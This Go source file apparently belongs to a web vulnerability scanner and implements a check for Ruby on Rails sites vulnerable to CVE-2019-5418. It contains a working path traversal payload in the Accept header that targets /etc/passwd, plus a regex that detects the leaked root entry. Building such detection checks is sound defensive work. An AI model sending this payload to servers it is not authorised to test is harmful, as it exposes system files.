package apps

import (
	"context"
	"net/http"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Rails{}) }

const ruleRails5418 = "app.rails.cve-2019-5418"

// maxRailsPages bounds the pages probed.
const maxRailsPages = 5

// passwdLine matches the root entry of /etc/passwd.
var passwdLine = regexp.MustCompile(`(?m)^root:[^:\n]*:0:0:[^\n]*$`)

// railsAccept asks a vulnerable Rails (CVE-2019-5418) to render
// /etc/passwd as the view: the "{{" ends the template lookup.
const railsAccept = "../../../../../../../../../../etc/passwd{{"

// Rails checks Ruby on Rails applications for file content disclosure
// through the Accept header (CVE-2019-5418), which only reads a file. It
// probes up to five HTML pages that show Rails (X-Runtime, Rails session
// cookies, or Rails' CSRF meta tags), so other sites get no requests.
type Rails struct{}

func (Rails) Meta() engine.Meta {
	return engine.Meta{
		ID:            "apps.rails",
		Name:          "Ruby on Rails",
		Description:   "On Rails sites, checks for file disclosure through the Accept header (CVE-2019-5418).",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "ruby")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "rails"},
		Rules:         []string{ruleRails5418},
		Observes:      []string{"technology"},
	}
}

func isRails(ex *httpx.Exchange) bool {
	h := ex.Response.Header
	if h.Get("X-Runtime") != "" {
		return true
	}
	for _, c := range h.Values("Set-Cookie") {
		if name, _, _ := strings.Cut(c, "="); strings.HasPrefix(name, "_") && strings.HasSuffix(name, "_session") {
			return true
		}
	}
	return strings.Contains(string(ex.Body), `name="csrf-param" content="authenticity_token"`)
}

func (Rails) Run(ctx context.Context, env *engine.Env) error {
	tried := 0
	for _, page := range pages(env) {
		if tried >= maxRailsPages {
			break
		}
		// Only pages Rails served (a site may mount Rails under a path),
		// and not pages that already contain a passwd line.
		if !isRails(page) {
			continue
		}
		if tried == 0 {
			env.Observe(finding.Observation{Kind: "technology", Subject: "Ruby on Rails",
				Data: map[string]string{"category": "framework", "source": "X-Runtime, session cookie, or CSRF meta tag",
					"url": page.Request.URL.String()}})
		}
		if page.Response.StatusCode != http.StatusOK || !isHTML(page) || passwdLine.Match(page.Body) {
			continue
		}
		tried++
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, page.Request.URL.String(), nil)
		if err != nil {
			continue
		}
		req.Header.Set("Accept", railsAccept)
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		if m := passwdLine.Find(ex.Body); m != nil {
			emit(env, ruleRails5418, ex, finding.ConfidenceCertain, string(m), map[string]string{"file": "/etc/passwd"})
			return nil
		}
	}
	return nil
}
